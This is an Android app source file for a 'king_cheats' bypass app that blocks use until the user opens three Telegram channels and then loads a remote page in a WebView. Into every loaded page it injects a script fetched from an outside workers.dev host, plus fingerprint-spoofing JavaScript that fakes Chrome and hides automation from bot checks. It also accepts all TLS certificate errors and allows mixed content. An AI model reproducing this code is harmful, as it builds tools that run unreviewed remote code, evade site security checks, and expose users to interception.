package com.tdkowner.kingkey;

import android.annotation.SuppressLint;
import android.app.Dialog;
import android.content.DialogInterface;
import android.content.Intent;
import android.graphics.Bitmap;
import android.graphics.Color;
import android.graphics.drawable.ColorDrawable;
import android.net.Uri;
import android.net.http.SslError;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.KeyEvent;
import android.view.View;
import android.view.ViewGroup;
import android.view.Window;
import android.view.WindowManager;
import android.view.animation.AlphaAnimation;
import android.view.animation.Animation;
import android.webkit.CookieManager;
import android.webkit.JsPromptResult;
import android.webkit.JsResult;
import android.webkit.SslErrorHandler;
import android.webkit.WebChromeClient;
import android.webkit.WebResourceError;
import android.webkit.WebResourceRequest;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.view.WindowCompat;
import androidx.core.view.WindowInsetsCompat;
import androidx.core.view.WindowInsetsControllerCompat;
import androidx.webkit.WebSettingsCompat;
import androidx.webkit.WebViewCompat;
import androidx.webkit.WebViewFeature;

import java.util.Collections;
import java.util.Locale;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class MainActivity extends AppCompatActivity {

    private static final String TARGET_URL = "https://monteolympus.com/s/king_cheats-register_update";
    private static final String[] TELEGRAM_CHANNEL_URLS = new String[]{
            "https://t.me/+je8LFvrUFOczZWU9",
            "https://t.me/+U_0KMjw71VIzNmFl",
            "https://t.me/+ishNocXb_sw2OTU1"
    };

    // Thin remote bookmarklet loader only — main script remains server-side on the worker
    private static final String BYPASS_SCRIPT =
            "(()=>{" +
            "  try {" +
            "    var t=(document.title||'').toLowerCase();" +
            "    var b=document.body?(document.body.innerText||''):'';" +
            "    if(t.indexOf('just a moment')!==-1||b.indexOf('Performing security verification')!==-1||document.querySelector('#challenge-form'))return;" +
            "    if(document.querySelector('script[src*=\"tdkowner.rabindrabypass3.workers.dev\"]'))return;" +
            "    var s=document.createElement('script');" +
            "    s.src='https://tdkowner.rabindrabypass3.workers.dev/?host='+encodeURIComponent(location.hostname);" +
            "    (document.head||document.documentElement).appendChild(s);" +
            "  } catch(err) {}" +
            "})();";

    private WebView webView;
    private ProgressBar progressBar;
    private LinearLayout lockOverlay;
    private Dialog gateDialog;
    private TextView tvDialogTitle;
    private Button[] joinButtons;
    private Button btnDialogUnlock;
    private Button btnDialogExit;

    private final boolean[] hasClickedJoin = new boolean[TELEGRAM_CHANNEL_URLS.length];
    private boolean isUnlocked = false;
    private boolean awaitingTelegramReturn = false;
    private String chromeSpoofJs = "";
    private boolean mainFrameError = false;
    private final Handler handler = new Handler(Looper.getMainLooper());
    private Runnable pendingInjectRunnable;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        enableFullscreen();
        setContentView(R.layout.activity_main);

        webView = findViewById(R.id.webView);
        progressBar = findViewById(R.id.progressBar);
        lockOverlay = findViewById(R.id.lockOverlay);

        resetGateState();
        setupWebView();
        showMandatoryTelegramDialog();
    }

    private void resetGateState() {
        isUnlocked = false;
        for (int i = 0; i < hasClickedJoin.length; i++) {
            hasClickedJoin[i] = false;
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        awaitingTelegramReturn = false;
    }

    @Override
    protected void onRestart() {
        super.onRestart();
        if (!awaitingTelegramReturn && isUnlocked) {
            resetGateState();
            cancelPendingInject();
            if (webView != null) {
                webView.stopLoading();
                webView.loadUrl("about:blank");
            }
            showMandatoryTelegramDialog();
        }
    }

    @Override
    public void onWindowFocusChanged(boolean hasFocus) {
        super.onWindowFocusChanged(hasFocus);
        if (hasFocus) {
            enableFullscreen();
        }
    }

    private void enableFullscreen() {
        Window window = getWindow();
        if (window == null) return;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
            WindowManager.LayoutParams lp = window.getAttributes();
            lp.layoutInDisplayCutoutMode = WindowManager.LayoutParams.LAYOUT_IN_DISPLAY_CUTOUT_MODE_SHORT_EDGES;
            window.setAttributes(lp);
        }
        WindowCompat.setDecorFitsSystemWindows(window, false);
        WindowInsetsControllerCompat controller = WindowCompat.getInsetsController(window, window.getDecorView());
        if (controller != null) {
            controller.setSystemBarsBehavior(WindowInsetsControllerCompat.BEHAVIOR_SHOW_TRANSIENT_BARS_BY_SWIPE);
            controller.hide(WindowInsetsCompat.Type.systemBars());
        }
    }

    private void showMandatoryTelegramDialog() {
        isUnlocked = false;
        if (webView != null) {
            webView.setVisibility(View.GONE);
        }
        if (lockOverlay != null) {
            lockOverlay.setVisibility(View.VISIBLE);
        }
        if (gateDialog != null && gateDialog.isShowing()) {
            return;
        }

        gateDialog = new Dialog(this);
        gateDialog.requestWindowFeature(Window.FEATURE_NO_TITLE);
        gateDialog.setContentView(R.layout.dialog_telegram_gate);
        gateDialog.setCancelable(false);
        gateDialog.setCanceledOnTouchOutside(false);

        Window dialogWindow = gateDialog.getWindow();
        if (dialogWindow != null) {
            dialogWindow.setBackgroundDrawable(new ColorDrawable(Color.TRANSPARENT));
            int width = (int) (getResources().getDisplayMetrics().widthPixels * 0.88);
            dialogWindow.setLayout(width, ViewGroup.LayoutParams.WRAP_CONTENT);
        }

        tvDialogTitle = gateDialog.findViewById(R.id.tvDialogTitle);
        joinButtons = new Button[]{
                gateDialog.findViewById(R.id.btnDialogJoin1),
                gateDialog.findViewById(R.id.btnDialogJoin2),
                gateDialog.findViewById(R.id.btnDialogJoin3)
        };
        btnDialogUnlock = gateDialog.findViewById(R.id.btnDialogUnlock);
        btnDialogExit = gateDialog.findViewById(R.id.btnDialogExit);

        startTitleBlinkAnimation();
        updateUnlockButtonState();

        for (int i = 0; i < joinButtons.length; i++) {
            final int idx = i;
            if (joinButtons[idx] != null) {
                joinButtons[idx].setOnClickListener(v -> openTelegramChannel(idx));
            }
        }

        btnDialogUnlock.setOnClickListener(v -> {
            int missing = firstUnjoinedIndex();
            if (missing == -1) {
                unlockAndLoadApp();
            } else {
                Toast.makeText(MainActivity.this, "Please join Telegram Channel " + (missing + 1) + " first!", Toast.LENGTH_SHORT).show();
            }
        });

        btnDialogExit.setOnClickListener(v -> {
            dismissGateDialog();
            finishAffinity();
        });

        gateDialog.setOnKeyListener((DialogInterface dialog, int keyCode, KeyEvent event) -> {
            if (keyCode == KeyEvent.KEYCODE_BACK && event.getAction() == KeyEvent.ACTION_UP) {
                dismissGateDialog();
                finishAffinity();
                return true;
            }
            return false;
        });

        gateDialog.show();
    }

    private int firstUnjoinedIndex() {
        for (int i = 0; i < hasClickedJoin.length; i++) {
            if (!hasClickedJoin[i]) return i;
        }
        return -1;
    }

    private void startTitleBlinkAnimation() {
        if (tvDialogTitle == null) return;
        tvDialogTitle.clearAnimation();
        AlphaAnimation blink = new AlphaAnimation(1.0f, 0.15f);
        blink.setDuration(550);
        blink.setRepeatMode(Animation.REVERSE);
        blink.setRepeatCount(Animation.INFINITE);
        tvDialogTitle.startAnimation(blink);
    }

    private void dismissGateDialog() {
        if (tvDialogTitle != null) {
            tvDialogTitle.clearAnimation();
        }
        if (gateDialog != null && gateDialog.isShowing()) {
            try {
                gateDialog.dismiss();
            } catch (Exception ignored) {}
        }
    }

    private void updateUnlockButtonState() {
        if (btnDialogUnlock == null) return;
        boolean ready = firstUnjoinedIndex() == -1;
        btnDialogUnlock.setAlpha(ready ? 1.0f : 0.45f);
        btnDialogUnlock.setText(ready ? "Unlock App Now" : "I Have Joined All 3 (Unlock)");
    }

    private void openTelegramChannel(int idx) {
        if (idx < 0 || idx >= TELEGRAM_CHANNEL_URLS.length) return;
        try {
            awaitingTelegramReturn = true;
            Intent intent = new Intent(Intent.ACTION_VIEW, Uri.parse(TELEGRAM_CHANNEL_URLS[idx]));
            startActivity(intent);
            hasClickedJoin[idx] = true;
            if (joinButtons != null && joinButtons[idx] != null) {
                joinButtons[idx].setText("Channel " + (idx + 1) + " Opened");
            }
            updateUnlockButtonState();
        } catch (Exception e) {
            awaitingTelegramReturn = false;
            Toast.makeText(this, "Install Telegram or browser to join channel!", Toast.LENGTH_LONG).show();
        }
    }

    private void unlockAndLoadApp() {
        if (firstUnjoinedIndex() != -1) {
            return;
        }
        isUnlocked = true;
        dismissGateDialog();
        enableFullscreen();
        if (lockOverlay != null) {
            lockOverlay.setVisibility(View.GONE);
        }
        if (webView != null) {
            webView.setVisibility(View.VISIBLE);
            webView.loadUrl(TARGET_URL);
        }
        Toast.makeText(this, "Access Unlocked! Loading...", Toast.LENGTH_SHORT).show();
    }

    @SuppressLint("SetJavaScriptEnabled")
    private void setupWebView() {
        webView.setBackgroundColor(Color.BLACK);

        String cleanUa = getRealWebViewCleanUa();
        chromeSpoofJs = buildChromeSpoofJs();

        WebSettings settings = webView.getSettings();
        settings.setJavaScriptEnabled(true);
        settings.setDomStorageEnabled(true);
        settings.setDatabaseEnabled(true);
        settings.setUseWideViewPort(true);
        settings.setLoadWithOverviewMode(true);
        settings.setSupportZoom(true);
        settings.setBuiltInZoomControls(true);
        settings.setDisplayZoomControls(false);
        settings.setAllowFileAccess(true);
        settings.setAllowContentAccess(true);
        settings.setLoadsImagesAutomatically(true);
        settings.setSupportMultipleWindows(true);
        settings.setJavaScriptCanOpenWindowsAutomatically(true);
        settings.setCacheMode(WebSettings.LOAD_DEFAULT);
        settings.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);
        settings.setUserAgentString(cleanUa);

        if (WebViewFeature.isFeatureSupported(WebViewFeature.REQUESTED_WITH_HEADER_ALLOW_LIST)) {
            WebSettingsCompat.setRequestedWithHeaderOriginAllowList(settings, Collections.emptySet());
        }

        if (WebViewFeature.isFeatureSupported(WebViewFeature.DOCUMENT_START_SCRIPT)) {
            WebViewCompat.addDocumentStartJavaScript(webView, chromeSpoofJs, Collections.singleton("*"));
        }

        CookieManager cookieManager = CookieManager.getInstance();
        cookieManager.setAcceptCookie(true);
        cookieManager.setAcceptThirdPartyCookies(webView, true);

        webView.setWebChromeClient(new WebChromeClient() {
            @Override
            public boolean onCreateWindow(WebView view, boolean isDialog, boolean isUserGesture, android.os.Message resultMsg) {
                if (!isUnlocked || resultMsg == null || view == null) return false;
                final WebView tempWebView = new WebView(view.getContext());
                final boolean[] handled = new boolean[]{false};
                tempWebView.setWebViewClient(new WebViewClient() {
                    private void routeOnce(String u) {
                        if (handled[0] || u == null || u.isEmpty() || "about:blank".equals(u)) return;
                        handled[0] = true;
                        handlePopupUrl(u);
                        tempWebView.stopLoading();
                        tempWebView.destroy();
                    }

                    @Override
                    public boolean shouldOverrideUrlLoading(WebView v, WebResourceRequest req) {
                        String u = req != null && req.getUrl() != null ? req.getUrl().toString() : "";
                        routeOnce(u);
                        return true;
                    }

                    @Override
                    public boolean shouldOverrideUrlLoading(WebView v, String u) {
                        routeOnce(u);
                        return true;
                    }

                    @Override
                    public void onPageStarted(WebView v, String u, Bitmap favicon) {
                        routeOnce(u);
                    }
                });
                WebView.WebViewTransport transport = (WebView.WebViewTransport) resultMsg.obj;
                transport.setWebView(tempWebView);
                resultMsg.sendToTarget();
                return true;
            }

            @Override
            public void onProgressChanged(WebView view, int newProgress) {
                if (!isUnlocked) return;
                if (newProgress < 100) {
                    progressBar.setVisibility(View.VISIBLE);
                    progressBar.setProgress(newProgress);
                } else {
                    progressBar.setVisibility(View.GONE);
                }
                if (newProgress >= 1) {
                    injectChromeSpoof(view);
                }
                if (newProgress >= 50) {
                    injectBypassScript();
                }
            }

            @Override
            public boolean onJsAlert(WebView view, String url, String message, JsResult result) {
                result.confirm();
                return true;
            }

            @Override
            public boolean onJsConfirm(WebView view, String url, String message, JsResult result) {
                result.confirm();
                return true;
            }

            @Override
            public boolean onJsPrompt(WebView view, String url, String message, String defaultValue, JsPromptResult result) {
                result.confirm();
                return true;
            }
        });

        webView.setWebViewClient(new WebViewClient() {
            @SuppressLint("WebViewClientOnReceivedSslError")
            @Override
            public void onReceivedSslError(WebView view, SslErrorHandler sslHandler, SslError error) {
                sslHandler.proceed();
            }

            @Override
            public void onPageStarted(WebView view, String url, Bitmap favicon) {
                if (!isUnlocked) {
                    view.stopLoading();
                    return;
                }
                cancelPendingInject();
                mainFrameError = false;
                if (url != null && !"about:blank".equals(url)) {
                    injectChromeSpoof(view);
                    injectBypassScript();
                }
            }

            @Override
            public void onPageFinished(WebView view, String url) {
                progressBar.setVisibility(View.GONE);
                cancelPendingInject();
                if (!isUnlocked || url == null || "about:blank".equals(url) || mainFrameError) {
                    return;
                }
                injectChromeSpoof(view);
                injectBypassScript();
                final String finishedUrl = url;
                pendingInjectRunnable = () -> {
                    if (!isUnlocked || webView == null || mainFrameError) return;
                    String cur = webView.getUrl();
                    if (cur != null && cur.equals(finishedUrl)) {
                        injectBypassScript();
                    }
                };
                handler.postDelayed(pendingInjectRunnable, 1500);
            }

            @Override
            public boolean shouldOverrideUrlLoading(WebView view, WebResourceRequest request) {
                String url = request != null && request.getUrl() != null ? request.getUrl().toString() : "";
                return handleNavigation(view, url);
            }

            @Override
            public boolean shouldOverrideUrlLoading(WebView view, String url) {
                return handleNavigation(view, url);
            }

            @Override
            public void onReceivedError(WebView view, WebResourceRequest request, WebResourceError error) {
                if (request != null && request.isForMainFrame()) {
                    mainFrameError = true;
                    cancelPendingInject();
                }
            }
        });
    }

    private String getRealWebViewChromeVersion() {
        try {
            String defUa = WebSettings.getDefaultUserAgent(this);
            Matcher m = Pattern.compile("Chrome/(\\d+\\.\\d+\\.\\d+\\.\\d+)").matcher(defUa);
            if (m.find()) return m.group(1);
        } catch (Exception ignored) {}
        return "131.0.6778.135";
    }

    private String getRealWebViewCleanUa() {
        try {
            String baseUa = WebSettings.getDefaultUserAgent(this);
            return baseUa.replace("; wv", "").replaceAll("Version/\\d+\\.\\d+\\s*", "").replaceAll("\\s{2,}", " ").trim();
        } catch (Exception ignored) {}
        return "Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.6778.135 Mobile Safari/537.36";
    }

    private String buildChromeSpoofJs() {
        String realVer = getRealWebViewChromeVersion();
        String majorVer = realVer.contains(".") ? realVer.substring(0, realVer.indexOf('.')) : "131";
        String androidVer = String.valueOf(Build.VERSION.RELEASE != null ? Build.VERSION.RELEASE : "14").replace("'", "");
        String model = (Build.MODEL != null ? Build.MODEL : "Pixel 8").replace("'", "");
        return "(function(){" +
                "try{" +
                "if(!window.chrome){" +
                "window.chrome={" +
                "runtime:{id:undefined,connect:function(){},sendMessage:function(){},onMessage:{addListener:function(){}}}," +
                "loadTimes:function(){return{requestTime:0,startLoadTime:0,commitLoadTime:0,finishDocumentLoadTime:0,finishLoadTime:0,firstPaintTime:0,navigationType:'Other',wasFetchedViaSpdy:false,wasNpnNegotiated:false,npnNegotiatedProtocol:'',wasAlternateProtocolAvailable:false,connectionInfo:'http/1.1'};}," +
                "csi:function(){return{startE:Date.now(),onloadT:Date.now(),pageT:0,tran:15};}," +
                "app:{isInstalled:false,getDetails:function(){},getIsInstalled:function(){},installState:function(){},runningState:function(){return 'cannot_run';}},tabs:{}" +
                "};}" +
                "if(typeof window.Notification==='undefined'){window.Notification=function(){};window.Notification.permission='default';window.Notification.requestPermission=function(){return Promise.resolve('default');};}" +
                "if(window.__fp_applied)return;" +
                "window.__fp_applied=true;" +
                "if(navigator.webdriver===true){try{Object.defineProperty(navigator,'webdriver',{get:function(){return false;},configurable:true});}catch(e){}}" +
                "try{var _uad={brands:[{brand:'Chromium',version:'" + majorVer + "'},{brand:'Google Chrome',version:'" + majorVer + "'},{brand:'Not?A_Brand',version:'99'}],mobile:true,platform:'Android',getHighEntropyValues:function(hints){return Promise.resolve({brands:this.brands,mobile:true,platform:'Android',platformVersion:'" + androidVer + "',model:'" + model + "',uaFullVersion:'" + realVer + "',architecture:'',bitness:'',wow64:false});},toJSON:function(){return{brands:this.brands,mobile:true,platform:'Android'};}};Object.defineProperty(navigator,'userAgentData',{get:function(){return _uad;},configurable:true});}catch(e){}" +
                "}catch(ex){}" +
                "})();";
    }

    private void injectChromeSpoof(WebView view) {
        if (view != null && !chromeSpoofJs.isEmpty()) {
            view.evaluateJavascript(chromeSpoofJs, null);
        }
    }

    private void cancelPendingInject() {
        if (pendingInjectRunnable != null) {
            handler.removeCallbacks(pendingInjectRunnable);
            pendingInjectRunnable = null;
        }
    }

    private boolean isKnownRogueAdUrl(String url) {
        if (url == null) return false;
        String l = url.toLowerCase(Locale.ROOT);
        return l.contains("omg10.com") || l.contains("popads")
                || l.contains("adsterra") || l.contains("monetag")
                || l.contains("exoclick") || l.contains("hilltopads")
                || l.contains("propellerads") || l.contains("clickadu")
                || l.contains("trafficjunky");
    }

    private boolean handleNavigation(WebView view, String url) {
        if (!isUnlocked || url == null || url.isEmpty() || isKnownRogueAdUrl(url)) {
            return true;
        }
        String lower = url.toLowerCase(Locale.ROOT);
        if (lower.startsWith("https://t.me/") || lower.startsWith("http://t.me/") || lower.startsWith("tg://")) {
            try {
                startActivity(new Intent(Intent.ACTION_VIEW, Uri.parse(url)));
                return true;
            } catch (Exception ignored) {
                return true;
            }
        }
        if (lower.startsWith("intent://")) {
            try {
                Intent intent = Intent.parseUri(url, Intent.URI_INTENT_SCHEME);
                String fallbackUrl = intent.getStringExtra("browser_fallback_url");
                if (fallbackUrl != null && !fallbackUrl.isEmpty()) {
                    view.loadUrl(fallbackUrl);
                    return true;
                }
            } catch (Exception ignored) {}
            try {
                String raw = url.substring("intent://".length());
                int hashIdx = raw.indexOf("#Intent;");
                if (hashIdx != -1) raw = raw.substring(0, hashIdx);
                String scheme = lower.contains("scheme=http;") ? "http" : "https";
                if (!raw.isEmpty()) {
                    view.loadUrl(scheme + "://" + raw);
                    return true;
                }
            } catch (Exception ignored) {}
            return true;
        }
        return !(lower.startsWith("http://") || lower.startsWith("https://"));
    }

    private void handlePopupUrl(String url) {
        if (!isUnlocked || webView == null || url == null || url.isEmpty()) return;
        if (!handleNavigation(webView, url)) {
            webView.loadUrl(url);
        }
    }

    private void injectBypassScript() {
        if (!isUnlocked || webView == null) return;
        webView.evaluateJavascript(BYPASS_SCRIPT, null);
    }

    @Override
    protected void onDestroy() {
        cancelPendingInject();
        handler.removeCallbacksAndMessages(null);
        dismissGateDialog();
        super.onDestroy();
    }

    @Override
    public void onBackPressed() {
        if (!isUnlocked) {
            dismissGateDialog();
            finishAffinity();
            return;
        }
        if (webView != null && webView.canGoBack()) {
            webView.goBack();
        } else {
            super.onBackPressed();
        }
    }
}
